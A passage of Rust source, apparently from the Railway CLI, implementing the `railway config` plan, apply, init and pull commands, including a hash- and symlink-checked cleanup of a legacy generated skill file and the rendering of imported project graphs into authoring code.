mod authoring;
mod environment;
mod migrate;
mod partials;
mod runner;

use self::authoring::AuthoringLang;

use std::{
    fs,
    path::{Path, PathBuf},
    process::Command as ProcessCommand,
};

use is_terminal::IsTerminal;
use sha2::{Digest, Sha256};

use crate::util::prompt::{prompt_confirm_with_default, prompt_select};

use super::*;

const LEGACY_CONFIG_SKILL_SHA256: &str =
    "08dff6674cd2df2d8a37fd2c0f3ef8aa506b353e88005331910387514430e00e";

/// Manage Railway configuration and IaC ownership
#[derive(Parser)]
pub struct Args {
    #[clap(subcommand)]
    command: Command,
}

#[derive(Parser)]
enum Command {
    /// Preview the changes Railway would make from the authoring file without applying them
    Plan(SharedArgs),

    /// Staged Railway configuration changes are not available yet; use `railway config plan` or `railway config apply`
    #[clap(hide = true)]
    Stage(SharedArgs),

    /// Apply the changes from the authoring file to the linked Railway project
    Apply(SharedArgs),

    /// Create .railway/railway.ts (or .py / .go) for this repo or import from the linked project
    Init(InitArgs),

    /// Import the linked Railway project's current configuration into the authoring file
    Pull(PullArgs),

    /// Translate railway.json / railway.toml into an authoring file
    Migrate(migrate::MigrateArgs),

    /// List, release, or transfer named IaC partial ownership without changing resources
    Partials(partials::Args),
}

#[derive(Parser, Clone)]
struct SharedArgs {
    /// Path to the Railway configuration file. Defaults to nearest .railway/railway.{ts,py,go}.
    #[clap(long)]
    file: Option<PathBuf>,

    /// Environment name or ID. Defaults to the linked environment.
    #[clap(long, value_name = "name|id")]
    environment: Option<String>,

    /// Project name or ID. Defaults to the linked project. A pin in the file still wins.
    #[clap(long, value_name = "name|id")]
    project: Option<String>,

    /// Output raw runner JSON.
    #[clap(long)]
    json: bool,

    /// Confirm prompts and proceed non-interactively.
    #[clap(long)]
    yes: bool,

    /// Allow destructive applies in non-interactive or agent sessions.
    #[clap(long)]
    confirm_destructive: bool,

    /// Ask Railway to decrypt variables while planning, when authorized.
    #[clap(long)]
    decrypt_variables: bool,

    /// Include generated graph TypeScript types in runner output.
    #[clap(long)]
    include_types: bool,

    /// Optional TypeScript runner binary. When set, plan/apply use railway-iac-ts instead of the CLI engine.
    #[clap(long)]
    runner: Option<String>,

    /// Show full change details.
    #[clap(long, alias = "full")]
    verbose: bool,

    /// Exit 2 when changes are pending, 0 when none (plan only). For CI gating.
    #[clap(long)]
    detailed_exit_code: bool,

    /// Print variable values in the plan instead of redacting them.
    #[clap(long)]
    show_values: bool,

    /// Write a pinned plan artifact. Plan only.
    #[clap(long)]
    out: Option<PathBuf>,

    /// Apply this pinned plan without re-evaluating the authoring file. Apply only.
    #[clap(long)]
    plan: Option<PathBuf>,

    /// Tree written into `--out`. Defaults to `git rev-parse HEAD:.railway`.
    #[clap(long)]
    source_tree: Option<String>,
}

#[derive(Clone, Copy)]
enum InitMode {
    GenerateFromRepo,
    ImportFromRailway,
    MinimalFile,
}

impl std::fmt::Display for InitMode {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            InitMode::GenerateFromRepo => {
                write!(f, "Scan this directory and suggest a basic setup")
            }
            InitMode::ImportFromRailway => write!(f, "Import an existing Railway project"),
            InitMode::MinimalFile => write!(f, "Create an empty configuration file"),
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, clap::ValueEnum)]
enum VariablesMode {
    Managed,
    Unmanaged,
}

impl VariablesMode {
    fn managed(self) -> bool {
        matches!(self, Self::Managed)
    }
}

impl std::fmt::Display for VariablesMode {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(match self {
            Self::Managed => "managed — this file owns every variable on these services",
            Self::Unmanaged => {
                "unmanaged — IaC never reads or writes variables (use with secret managers like Doppler)"
            }
        })
    }
}

fn session_is_interactive() -> bool {
    std::io::stdout().is_terminal() && std::io::stdin().is_terminal()
}

fn resolve_variables_mode(flag: Option<VariablesMode>, interactive: bool) -> Result<VariablesMode> {
    if let Some(mode) = flag {
        return Ok(mode);
    }
    if !interactive {
        bail!("Pass --variables=managed or --variables=unmanaged.");
    }
    prompt_select(
        "How should this file treat variables?",
        vec![VariablesMode::Managed, VariablesMode::Unmanaged],
    )
}

fn reject_unmanaged_include(mode: VariablesMode, values: PulledValues) -> Result<()> {
    if mode.managed() {
        return Ok(());
    }
    match values {
        PulledValues::All => {
            bail!("--include-variables cannot be used with --variables=unmanaged.")
        }
        PulledValues::References => {
            bail!("--include-references cannot be used with --variables=unmanaged.")
        }
        PulledValues::Masked => {}
    }
    Ok(())
}

fn variables_policy_written(mode: VariablesMode) -> &'static str {
    match mode {
        VariablesMode::Managed => {
            "Variables are managed — this file owns every variable on these services."
        }
        VariablesMode::Unmanaged => {
            "Variables are unmanaged — IaC never reads or writes variables (use with secret managers like Doppler)."
        }
    }
}

#[derive(Parser)]
struct InitArgs {
    /// Overwrite an existing authoring file.
    #[clap(long)]
    force: bool,

    /// Who owns service variables when importing: `managed` or `unmanaged`.
    #[clap(long, value_enum, value_name = "managed|unmanaged")]
    variables: Option<VariablesMode>,
}

#[derive(Parser)]
struct PullArgs {
    /// Overwrite an existing authoring file.
    #[clap(long)]
    force: bool,

    /// Environment name or ID. Defaults to the linked environment.
    #[clap(long, value_name = "name|id")]
    environment: Option<String>,

    /// Project name or ID. Defaults to the linked project.
    #[clap(long, value_name = "name|id")]
    project: Option<String>,

    /// Write the project UUID into the file so a later plan refuses another link.
    #[clap(long)]
    pin: bool,

    /// Output raw imported graph JSON instead of writing files.
    #[clap(long)]
    json: bool,

    /// Optional TypeScript runner binary. When set, plan/apply use railway-iac-ts instead of the CLI engine.
    #[clap(long)]
    runner: Option<String>,

    /// Omit unknown imported variables instead of rendering them as preserve().
    #[clap(long)]
    omit_preserved_variables: bool,

    /// Decrypt and inline non-sealed variable values into the authoring file.
    #[clap(long)]
    include_variables: bool,

    /// Inline variables whose value is only Railway references (`${{...}}`); every other value stays preserve().
    #[clap(long, conflicts_with = "include_variables")]
    include_references: bool,

    /// Ask an agent to turn imported state into idiomatic authoring code.
    #[clap(long)]
    agent: bool,

    /// Who owns service variables: `managed` or `unmanaged`.
    #[clap(long, value_enum, value_name = "managed|unmanaged")]
    variables: Option<VariablesMode>,
}

pub async fn command(args: Args) -> Result<()> {
    // Ownership management must also work without an authoring file and must
    // not perform the legacy authoring-skill cleanup below.
    if let Command::Partials(args) = args.command {
        return partials::command(args).await;
    }
    if let Ok(cwd) = std::env::current_dir() {
        match remove_generated_legacy_skill(&cwd, LEGACY_CONFIG_SKILL_SHA256) {
            Ok(true) => eprintln!(
                "{} {}",
                "Removed".dimmed(),
                ".agents/skills/railway-config".cyan()
            ),
            Ok(false) => {}
            Err(error) => eprintln!(
                "{} Failed to remove the generated railway-config skill: {error}",
                "Warning:".yellow()
            ),
        }
    }

    match args.command {
        Command::Plan(args) => {
            if args.yes {
                bail!("--yes is only valid with `railway config apply`.");
            }
            if args.confirm_destructive {
                bail!("--confirm-destructive is only valid with `railway config apply`.");
            }
            if args.plan.is_some() {
                bail!("--plan is only valid with `railway config apply`.");
            }
            run_sync(args, false, false).await
        }
        Command::Stage(_args) => bail!(
            "Staged Railway configuration changes are not available yet. Run `railway config plan` to preview changes or `railway config apply` to apply them."
        ),
        Command::Apply(args) => {
            if args.detailed_exit_code {
                bail!("--detailed-exit-code is only valid with `railway config plan`.");
            }
            if args.out.is_some() {
                bail!("--out is only valid with `railway config plan`.");
            }
            if args.source_tree.is_some() {
                bail!("--source-tree is only valid with `railway config plan`.");
            }
            run_sync(args, false, true).await
        }
        Command::Init(args) => init_config(args).await,
        Command::Pull(args) => pull_config(args).await,
        Command::Migrate(args) => migrate::migrate_config(args).await,
        Command::Partials(_) => unreachable!(),
    }
}

/// True when every component under `root` is a real directory rather than a
/// symlink. The path components here come from the checked-out repository, and
/// this runs before the requested command, so a link anywhere in the chain
/// would redirect the cleanup at a directory outside the project.
fn path_is_symlink_free(root: &Path, components: &[&str]) -> Result<bool> {
    let mut current = root.to_path_buf();
    for component in components {
        current.push(component);
        match fs::symlink_metadata(&current) {
            Ok(metadata) if metadata.file_type().is_symlink() => return Ok(false),
            Ok(_) => {}
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(false),
            Err(error) => {
                return Err(error)
                    .with_context(|| format!("Failed to inspect {}", current.display()));
            }
        }
    }
    Ok(true)
}

fn remove_generated_legacy_skill(cwd: &Path, expected_hash: &str) -> Result<bool> {
    // This is an unprompted recursive delete that runs on every `railway
    // config` invocation, before dispatch and before auth, against a path built
    // from repository content. Refuse it unless the whole chain is ordinary
    // directories inside the project.
    if !path_is_symlink_free(cwd, &[".agents", "skills", "railway-config"])? {
        return Ok(false);
    }

    let skill_dir = cwd.join(".agents").join("skills").join("railway-config");
    let skill_file = skill_dir.join("SKILL.md");

    match fs::symlink_metadata(&skill_file) {
        Ok(metadata) if !metadata.file_type().is_file() => return Ok(false),
        Ok(_) => {}
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(false),
        Err(error) => {
            return Err(error)
                .with_context(|| format!("Failed to inspect {}", skill_file.display()));
        }
    }

    // Belt and braces: the resolved directory must still sit under the resolved
    // project root, in case a component was swapped between the checks above.
    let canonical_root =
        fs::canonicalize(cwd).with_context(|| format!("Failed to resolve {}", cwd.display()))?;
    let canonical_dir = fs::canonicalize(&skill_dir)
        .with_context(|| format!("Failed to resolve {}", skill_dir.display()))?;
    if !canonical_dir.starts_with(&canonical_root) {
        return Ok(false);
    }

    let contents = match fs::read(&skill_file) {
        Ok(contents) => contents,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(false),
        Err(error) => {
            return Err(error).with_context(|| format!("Failed to read {}", skill_file.display()));
        }
    };

    if format!("{:x}", Sha256::digest(&contents)) != expected_hash {
        return Ok(false);
    }

    // Remove only the file we recognised, then the directory if that emptied
    // it. Anything the user added alongside the generated skill survives.
    fs::remove_file(&skill_file)
        .with_context(|| format!("Failed to remove {}", skill_file.display()))?;
    let _ = fs::remove_dir(&skill_dir);
    Ok(true)
}

async fn init_config(args: InitArgs) -> Result<()> {
    let cwd = std::env::current_dir().context("Unable to get current directory")?;
    let project_name = cwd
        .file_name()
        .and_then(|name| name.to_str())
        .unwrap_or("railway-project")
        .to_string();

    let railway_dir = cwd.join(".railway");
    let railway_file = authoring_file_for_write(&cwd)?;
    let lang = AuthoringLang::from_path(&railway_file).unwrap_or(AuthoringLang::TypeScript);
    let readme_file = railway_dir.join("README.md");
    let relative_file = format!(".railway/{}", lang.file_name());

    create_parent(&railway_file)?;

    let init_mode = if railway_file.exists() || !std::io::stdout().is_terminal() {
        InitMode::GenerateFromRepo
    } else {
        println!();
        println!("{}", "Initialize Railway configuration".bold());
        println!("Railway will create the files that define your project infrastructure as code.");
        println!("{} {}", "Main file".dimmed(), relative_file.cyan());
        println!(
            "{} {}",
            "Docs".dimmed(),
            "https://docs.railway.com/infrastructure-as-code".cyan()
        );
        println!();
        prompt_select(
            "How should Railway start?",
            vec![
                InitMode::GenerateFromRepo,
                InitMode::ImportFromRailway,
                InitMode::MinimalFile,
            ],
        )?
    };

    let mut imported_variables = None;
    match init_mode {
        InitMode::GenerateFromRepo => write_new(
            &railway_file,
            &railway_stub_from_repo(&cwd, &project_name, lang),
            args.force,
        )?,
        InitMode::ImportFromRailway => {
            let mode = resolve_variables_mode(args.variables, session_is_interactive())?;
            write_pulled_config(
                &railway_file,
                args.force,
                None,
                true,
                PulledValues::Masked,
                None,
                None,
                false,
                mode.managed(),
            )
            .await?;
            imported_variables = Some(mode);
        }
        InitMode::MinimalFile => write_new(
            &railway_file,
            &railway_stub(&project_name, lang),
            args.force,
        )?,
    }
    write_new(&readme_file, &iac_readme(lang), args.force)?;
    write_language_support_files(lang, &railway_dir)?;

    println!("{}", "Railway configuration initialized".green().bold());
    println!(
        "{} {}",
        match init_mode {
            InitMode::ImportFromRailway => "Imported",
            _ => "Created",
        }
        .dimmed(),
        railway_file.display().to_string().cyan()
    );
    println!(
        "{} {}",
        "Created".dimmed(),
        readme_file.display().to_string().cyan()
    );
    println!();
    println!("{}", "Next steps".bold());
    if let Some(mode) = imported_variables {
        println!("  {} {}", "•".cyan(), variables_policy_written(mode));
    }
    println!(
        "  {} Edit {} to describe your Railway project.",
        "•".cyan(),
        relative_file.cyan()
    );
    println!(
        "  {} Run {} to preview changes.",
        "•".cyan(),
        "railway config plan".cyan()
    );
    println!(
        "  {} Run {} to apply them.",
        "•".cyan(),
        "railway config apply".cyan()
    );
    println!(
        "  {} Read the guide and reference at {}.",
        "•".cyan(),
        "https://docs.railway.com/infrastructure-as-code".cyan()
    );

    Ok(())
}

fn create_parent(path: &Path) -> Result<()> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)
            .with_context(|| format!("Failed to create {}", parent.display()))?;
    }
    Ok(())
}

fn write_language_support_files(lang: AuthoringLang, railway_dir: &Path) -> Result<()> {
    match lang {
        AuthoringLang::Go => {
            write_asset_if_missing(
                &railway_dir.join("go.mod"),
                "module railway-config\n\ngo 1.22\n\nrequire github.com/railwayapp/railway-go-sdk v0.5.0\n",
            )?;
        }
        AuthoringLang::Python => {
            write_asset_if_missing(
                &railway_dir.join("requirements.txt"),
                "railway-sdk>=0.6.0\n",
            )?;
        }
        AuthoringLang::TypeScript => {}
    }
    Ok(())
}

fn write_asset_if_missing(path: &Path, contents: &str) -> Result<bool> {
    if path.exists() {
        return Ok(false);
    }
    fs::write(path, contents).with_context(|| format!("Failed to write {}", path.display()))?;
    Ok(true)
}

fn write_new(path: &Path, contents: &str, force: bool) -> Result<()> {
    if path.exists() && !force {
        bail!(
            "{} already exists. Re-run with --force to overwrite it.",
            path.display()
        );
    }
    fs::write(path, contents).with_context(|| format!("Failed to write {}", path.display()))
}

async fn pull_config(args: PullArgs) -> Result<()> {
    let cwd = std::env::current_dir().context("Unable to get current directory")?;
    let railway_file = authoring_file_for_write(&cwd)?;
    let lang = AuthoringLang::from_path(&railway_file).unwrap_or(AuthoringLang::TypeScript);
    let relative_file = format!(".railway/{}", lang.file_name());
    // Assets go next to the authoring file, which may be in an ancestor's .railway.
    let railway_dir = railway_file
        .parent()
        .map(Path::to_path_buf)
        .unwrap_or_else(|| cwd.join(".railway"));
    let readme_file = railway_dir.join("README.md");

    let mode = if args.json {
        args.variables
    } else {
        Some(resolve_variables_mode(
            args.variables,
            session_is_interactive(),
        )?)
    };
    let values = PulledValues::from_flags(args.include_variables, args.include_references);
    if let Some(mode) = mode {
        reject_unmanaged_include(mode, values)?;
    }
    if args.include_variables {
        eprintln!(
            "{} non-sealed variables, including secrets, will be decrypted and included in the spec",
            "Warning:".yellow().bold()
        );
    }

    if args.json {
        let graph = load_pulled_import(args.runner, values, args.environment, args.project)
            .await?
            .graph;
        println!("{}", serde_json::to_string_pretty(&graph)?);
        return Ok(());
    }
    let mode = mode.expect("variables policy is resolved when writing a file");

    create_parent(&railway_file)?;
    let function_files = write_pulled_config(
        &railway_file,
        args.force,
        args.runner,
        !args.omit_preserved_variables,
        values,
        args.environment,
        args.project,
        args.pin,
        mode.managed(),
    )
    .await?;
    let wrote_readme = write_asset_if_missing(&readme_file, &iac_readme(lang))?;
    write_language_support_files(lang, railway_dir.as_path())?;

    println!("{}", "Railway configuration imported".green().bold());
    println!(
        "{} {}",
        "Updated".dimmed(),
        railway_file.display().to_string().cyan()
    );
    for file in &function_files.written {
        println!(
            "{} {}",
            "Updated".dimmed(),
            file.display().to_string().cyan()
        );
    }
    for file in &function_files.stale {
        println!(
            "{} {} {}",
            "Kept".dimmed(),
            file.display().to_string().cyan(),
            "(no function with this name on Railway; delete it if the function is gone)".dimmed()
        );
    }
    if wrote_readme {
        println!(
            "{} {}",
            "Created".dimmed(),
            readme_file.display().to_string().cyan()
        );
    }
    println!();
    println!("{}", "Next steps".bold());
    println!("  {} {}", "•".cyan(), variables_policy_written(mode));
    println!(
        "  {} Review {} and remove anything you do not want managed from code.",
        "•".cyan(),
        relative_file.cyan()
    );
    println!(
        "  {} Run {} to verify it matches Railway.",
        "•".cyan(),
        "railway config plan".cyan()
    );
    if args.agent {
        println!(
            "  {} Ask your agent to clean this import into idiomatic Railway configuration.",
            "•".cyan()
        );
    }

    Ok(())
}

async fn write_pulled_config(
    path: &Path,
    force: bool,
    runner: Option<String>,
    preserve_variables: bool,
    values: PulledValues,
    environment: Option<String>,
    project: Option<String>,
    pin: bool,
    variables_managed: bool,
) -> Result<WrittenFunctionSources> {
    let imported = load_pulled_import(runner, values, environment, project).await?;
    let lang = AuthoringLang::from_path(path).unwrap_or(AuthoringLang::TypeScript);
    let project_id = if pin {
        Some(
            imported
                .project_id
                .as_deref()
                .context("Railway did not return a project id to pin")?,
        )
    } else {
        None
    };
    write_new(
        path,
        &render_graph_as_railway_following(
            &imported.graph,
            preserve_variables,
            lang,
            variables_managed,
            imported.pr_repo.as_deref(),
            project_id,
        ),
        force,
    )?;
    write_function_sources(path, &function_source_files(&imported.graph))
}

/// Writes each function's decoded source beside the config file, at the
/// `codeFile` path the rendered `fn()` references. The config file is already
/// written, so an existing source file is overwritten rather than refused:
/// the two always travel together.
fn write_function_sources(
    config_path: &Path,
    files: &std::collections::BTreeMap<String, FunctionSourceFile>,
) -> Result<WrittenFunctionSources> {
    let config_dir = config_path.parent().unwrap_or_else(|| Path::new("."));
    let mut written = Vec::new();
    for file in files.values() {
        let target = config_dir.join(&file.relative_path);
        create_parent(&target)?;
        fs::write(&target, &file.code)
            .with_context(|| format!("Failed to write {}", target.display()))?;
        written.push(target);
    }
    let stale = stale_function_sources(&config_dir.join(FUNCTIONS_DIR), &written);
    Ok(WrittenFunctionSources { written, stale })
}

#[derive(Debug, Default, PartialEq)]
struct WrittenFunctionSources {
    written: Vec<PathBuf>,
    /// `functions/*.ts` from an earlier pull that no function on Railway
    /// matched this time. Never deleted: the user decides.
    stale: Vec<PathBuf>,
}

fn stale_function_sources(functions_dir: &Path, written: &[PathBuf]) -> Vec<PathBuf> {
    let Ok(entries) = fs::read_dir(functions_dir) else {
        return Vec::new();
    };
    let mut stale: Vec<PathBuf> = entries
        .filter_map(|entry| entry.ok())
        .map(|entry| entry.path())
        .filter(|path| path.extension().and_then(|ext| ext.to_str()) == Some("ts"))
        .filter(|path| !written.iter().any(|kept| kept == path))
        .collect();
    stale.sort();
    stale
}

/// Which variable values `config pull` writes; anything not written is preserve().
#[derive(Clone, Copy, Debug, PartialEq)]
enum PulledValues {
    Masked,
    References,
    All,
}

impl PulledValues {
    fn from_flags(include_variables: bool, include_references: bool) -> Self {
        match (include_variables, include_references) {
            (true, _) => Self::All,
            (false, true) => Self::References,
            (false, false) => Self::Masked,
        }
    }
}

async fn load_pulled_import(
    runner: Option<String>,
    values: PulledValues,
    environment: Option<String>,
    project: Option<String>,
) -> Result<CurrentImport> {
    let decrypt = values != PulledValues::Masked;
    let mut imported = load_current_import(runner, decrypt, environment, project).await?;
    if values == PulledValues::References {
        keep_only_reference_variables(&mut imported.graph);
    }
    Ok(imported)
}

/// Downgrades every variable whose value is not made only of references to preserve().
fn keep_only_reference_variables(graph: &mut runner::DesiredGraph) {
    for variables in graph
        .resources
        .iter_mut()
        .filter_map(|resource| resource.variables.as_mut())
    {
        for value in variables.values_mut() {
            if is_reference_variable(value) {
                continue;
            }
            let generator = value
                .get("generator")
                .filter(|generator| !generator.is_null())
                .cloned();
            *value = serde_json::json!({ "type": "preserve" });
            if let Some(generator) = generator {
                value["generator"] = generator;
            }
        }
    }
}

fn is_reference_variable(value: &serde_json::Value) -> bool {
    let generated = value
        .get("generator")
        .is_some_and(|generator| !generator.is_null());
    match value.get("type").and_then(|kind| kind.as_str()) {
        Some("reference" | "sharedReference") => !generated,
        Some("literal") => {
            !generated
                && value
                    .get("value")
                    .and_then(|text| text.as_str())
                    .is_some_and(crate::iac::is_reference_only)
        }
        _ => false,
    }
}

struct CurrentImport {
    graph: runner::DesiredGraph,
    pr_repo: Option<String>,
    project_id: Option<String>,
}

async fn load_current_graph(
    runner: Option<String>,
    decrypt_variables: bool,
    environment: Option<String>,
    project: Option<String>,
) -> Result<runner::DesiredGraph> {
    Ok(
        load_current_import(runner, decrypt_variables, environment, project)
            .await?
            .graph,
    )
}

async fn load_current_import(
    runner: Option<String>,
    decrypt_variables: bool,
    environment: Option<String>,
    project: Option<String>,
) -> Result<CurrentImport> {
    // The native engine's `current` command reads live state and does not
    // evaluate an authoring file. The legacy TypeScript runner still requires
    // a file on disk, so keep a throwaway stub only on that path.
    let temp_dir = if crate::iac::use_legacy_ts_runner(runner.as_deref()) {
        Some(write_pull_stub()?)
    } else {
        None
    };
    let file = temp_dir.as_ref().map(|dir| dir.path().join("railway.ts"));

    let args = runner::Args {
        file,
        stage: false,
        json: true,
        yes: false,
        confirm_destructive: false,
        apply: false,
        decrypt_variables,
        include_types: false,
        runner,
        verbose: false,
        detailed_exit_code: false,
        show_values: false,
        out: None,
        plan: None,
        source_tree: None,
        environment,
        project,
    };
    let response = runner::run(&args, "current").await?;
    drop(temp_dir);

    if !response.ok {
        let diagnostics = response
            .diagnostics
            .iter()
            .map(|diagnostic| {
                if diagnostic.path.is_empty() {
                    diagnostic.message.clone()
                } else {
                    format!("{}: {}", diagnostic.path, diagnostic.message)
                }
            })
            .collect::<Vec<_>>()
            .join("\n");
        if diagnostics.is_empty() {
            bail!("Could not import Railway configuration because planning returned diagnostics.");
        }
        bail!("Could not import Railway configuration:\n{diagnostics}");
    }

    let pr_repo = response.pull_pr_repo().map(str::to_string);
    let project_id = response.project_id().map(str::to_string);
    Ok(CurrentImport {
        graph: response
            .current_graph
            .context("Railway did not return current project state")?,
        pr_repo,
        project_id,
    })
}

fn write_pull_stub() -> Result<tempfile::TempDir> {
    let temp_dir = tempfile::Builder::new()
        .prefix(".railway-config-pull-")
        .tempdir_in(std::env::current_dir().context("Unable to get current directory")?)
        .context("Failed to create temporary Railway config directory")?;
    let temp_file = temp_dir.path().join("railway.ts");
    {
        use std::io::Write;
        let mut file = fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&temp_file)
            .context("Failed to create temporary Railway config")?;
        file.write_all(railway_stub("import-placeholder", AuthoringLang::TypeScript).as_bytes())
            .context("Failed to write temporary Railway config")?;
    }
    Ok(temp_dir)
}

fn render_graph_as_railway(
    graph: &runner::DesiredGraph,
    preserve_variables: bool,
    lang: AuthoringLang,
    variables_managed: bool,
) -> String {
    render_graph_as_railway_following(
        graph,
        preserve_variables,
        lang,
        variables_managed,
        None,
        None,
    )
}

/// The image a database runs. Pull writes it for every database, in or out of
/// a cluster: a helper alone states its own default image and major.
fn database_image(resource: &runner::DesiredResource) -> Option<&str> {
    if resource.r#type != "database" {
        return None;
    }
    resource.image.as_deref()
}

/// Whether pull writes this database through its engine helper (`postgres()`)
/// rather than `database()` with the image it runs.
fn uses_engine_helper(resource: &runner::DesiredResource) -> bool {
    resource.r#type == "database" && database_image(resource).is_none()
}

/// The last argument of `database()`: the image, with what the engine helper
/// would have taken in that language.
fn database_image_config(
    lang: AuthoringLang,
    image: &str,
    region: Option<&str>,
    volume: Option<&serde_json::Value>,
) -> String {
    match lang {
        AuthoringLang::TypeScript => {
            let mut config = serde_json::Map::new();
            config.insert("image".to_string(), serde_json::json!(image));
            if let Some(region) = region {
                config.insert("region".to_string(), serde_json::json!(region));
            }
            if let Some(volume) = volume {
                config.insert("volume".to_string(), volume.clone());
            }
            ts_value(&serde_json::Value::Object(config))
        }
        AuthoringLang::Python => {
            let mut fields = vec![format!("image={image:?}")];
            fields.extend(region.map(|region| format!("region={region:?}")));
            fields.join(", ")
        }
        AuthoringLang::Go => {
            let mut fields = vec![format!("\"image\": {image:?}")];
            fields.extend(region.map(|region| format!("\"region\": {region:?}")));
            format!("map[string]any{{{}}}", fields.join(", "))
        }
    }
}

fn render_graph_as_railway_following(
    graph: &runner::DesiredGraph,
    preserve_variables: bool,
    lang: AuthoringLang,
    variables_managed: bool,
    pr_repo: Option<&str>,
    project_id: Option<&str>,
) -> String {
    let stripped;
    let graph = if variables_managed {
        graph
    } else {
        let mut copy = graph.clone();
        for resource in &mut copy.resources {
            resource.variables = None;
        }
        stripped = copy;
        &stripped
    };
    let preserve_variables = preserve_variables && variables_managed;
    let mut imports = vec!["defineRailway", "project", "service"];
    if graph
        .resources
        .iter()
        .any(|resource| resource.r#type == "bucket")
    {
        imports.push("bucket");
    }
    if graph
        .resources
        .iter()
        .any(|resource| resource.r#type == "volume")
    {
        imports.push("volume");
    }
    if graph
        .resources
        .iter()
        .any(|resource| resource.r#type == "group" || resource.group_id.is_some())
    {
        imports.push("group");
    }
    if graph.resources.iter().any(|resource| {
        resource
            .source
            .as_ref()
            .and_then(|source| source.get("repo"))
            .is_some()
    }) {
        imports.push("github");
    }
    let function_files = function_source_files(graph);
    if graph.resources.iter().any(|resource| {
        resource
            .source
            .as_ref()
            .and_then(|source| source.get("image"))
            .is_some()
            && resource.r#type == "service"
            // Python functions pin the runtime with `runtime=`, not `image()`.
            && (lang != AuthoringLang::Python
                || !function_files.contains_key(resource.address.as_deref().unwrap_or(&resource.name)))
    }) {
        imports.push("image");
    }
    if preserve_variables && graph.resources.iter().any(has_preserved_variables) {
        imports.push("preserve");
    }
    if !function_files.is_empty() {
        imports.push("fn");
    }
    if graph
        .resources
        .iter()
        .any(|resource| database_image(resource).is_some())
    {
        imports.push("database");
    }
    if graph.resources.iter().any(|resource| {
        uses_engine_helper(resource) && resource.engine.as_deref() == Some("postgres")
    }) {
        imports.push("postgres");
    }
    if graph
        .resources
        .iter()
        .any(|resource| uses_engine_helper(resource) && resource.engine.as_deref() == Some("redis"))
    {
        imports.push("redis");
    }
    if graph
        .resources
        .iter()
        .any(|resource| uses_engine_helper(resource) && resource.engine.as_deref() == Some("mysql"))
    {
        imports.push("mysql");
    }
    if graph
        .resources
        .iter()
        .any(|resource| uses_engine_helper(resource) && resource.engine.as_deref() == Some("mongo"))
    {
        imports.push("mongo");
    }
    imports.sort();
    imports.dedup();

    let mut out = render_preamble(lang, &imports);

    let source_aliases = shared_github_sources(graph);
    for (alias, source) in &source_aliases {
        out.push_str(&assign_stmt(
            lang,
            alias,
            &render_source_following(source, lang, omit_pulled_branch(source, pr_repo)),
        ));
    }
    if !source_aliases.is_empty() {
        out.push('\n');
    }

    // Source aliases share the module scope with resource idents; seed the pool so a
    // repo `frontend` and a service `frontend` never both become `const frontend`.
    let mut names: Vec<String> = source_aliases.keys().cloned().collect();
    let mut resource_names = std::collections::HashMap::new();
    let mut group_names = std::collections::HashMap::new();
    let import_names: std::collections::HashSet<&str> = imports.iter().copied().collect();
    for resource in graph
        .resources
        .iter()
        .filter(|resource| resource.r#type != "group")
    {
        let var_name =
            unique_resource_ident(&resource.name, &resource.r#type, &import_names, &names);
        let resource_key = resource
            .address
            .as_deref()
            .unwrap_or(&resource.name)
            .to_string();
        resource_names.insert(resource_key, var_name.clone());
        names.push(var_name);
    }

    let mut render_resources = graph
        .resources
        .iter()
        .filter(|resource| resource.r#type != "group")
        .collect::<Vec<_>>();
    render_resources.sort_by_key(|resource| match resource.r#type.as_str() {
        "database" => 0,
        "volume" => 1,
        "bucket" => 2,
        "service" => 3,
        _ => 4,
    });

    for resource in render_resources {
        let resource_key = resource
            .address
            .as_deref()
            .unwrap_or(&resource.name)
            .to_string();
        let Some(var_name) = resource_names.get(&resource_key).cloned() else {
            continue;
        };
        match resource.r#type.as_str() {
            "database" => {
                let helper = match resource.engine.as_deref() {
                    Some("postgres") => "postgres",
                    Some("redis") => "redis",
                    Some("mysql") => "mysql",
                    Some("mongo") => "mongo",
                    _ => "service",
                };
                if helper == "service" {
                    out.push_str(&assign_stmt(
                        lang,
                        &var_name,
                        &call_helper(lang, "service", &[ts_string(&resource.name)]),
                    ));
                } else {
                    let mut args = vec![ts_string(&resource.name)];
                    let region = database_region(resource.deploy.as_ref());
                    if lang == AuthoringLang::TypeScript
                        && (region.is_some() || resource.volume.is_some())
                    {
                        let mut config = serde_json::Map::new();
                        if let Some(region) = region {
                            config.insert("region".to_string(), serde_json::json!(region));
                        }
                        if let Some(volume) = &resource.volume {
                            config.insert("volume".to_string(), volume.clone());
                        }
                        args.push(ts_value(&serde_json::Value::Object(config)));
                    } else if let Some(region) = region {
                        args.push(region_arg(lang, region));
                    }
                    // The image the database runs, not the engine default.
                    let call = match database_image(resource) {
                        Some(image) => call_helper(
                            lang,
                            "database",
                            &[
                                ts_string(&resource.name),
                                ts_string(helper),
                                database_image_config(
                                    lang,
                                    image,
                                    region,
                                    resource.volume.as_ref(),
                                ),
                            ],
                        ),
                        None => call_helper(lang, helper, &args),
                    };
                    out.push_str(&assign_stmt(lang, &var_name, &call));
                    render_database_deploy_overrides(
                        resource.deploy.as_ref(),
                        &var_name,
                        lang,
                        &mut out,
                    );
                    render_database_variable_overrides(
                        resource,
                        &var_name,
                        lang,
                        preserve_variables,
                        &mut out,
                    );
                    render_database_networking_overrides(
                        resource.networking.as_ref(),
                        &var_name,
                        lang,
                        &mut out,
                    );
                }
            }
            "service" => {
                if let Some(file) = function_files.get(&resource_key) {
                    let body = render_function_body(
                        resource,
                        &file.relative_path,
                        &resource_names,
                        preserve_variables,
                        lang,
                    );
                    out.push_str(&assign_stmt(
                        lang,
                        &var_name,
                        &service_call_with(lang, "fn", &ts_string(&resource.name), &body),
                    ));
                    continue;
                }
                let body = render_service_body_following(
                    resource,
                    &source_aliases,
                    &resource_names,
                    preserve_variables,
                    lang,
                    pr_repo,
                );
                out.push_str(&assign_stmt(
                    lang,
                    &var_name,
                    &service_call(lang, &ts_string(&resource.name), &body),
                ));
            }
            "bucket" | "volume" => {
                let helper = resource.r#type.as_str();
                let config = resource
                    .config
                    .as_ref()
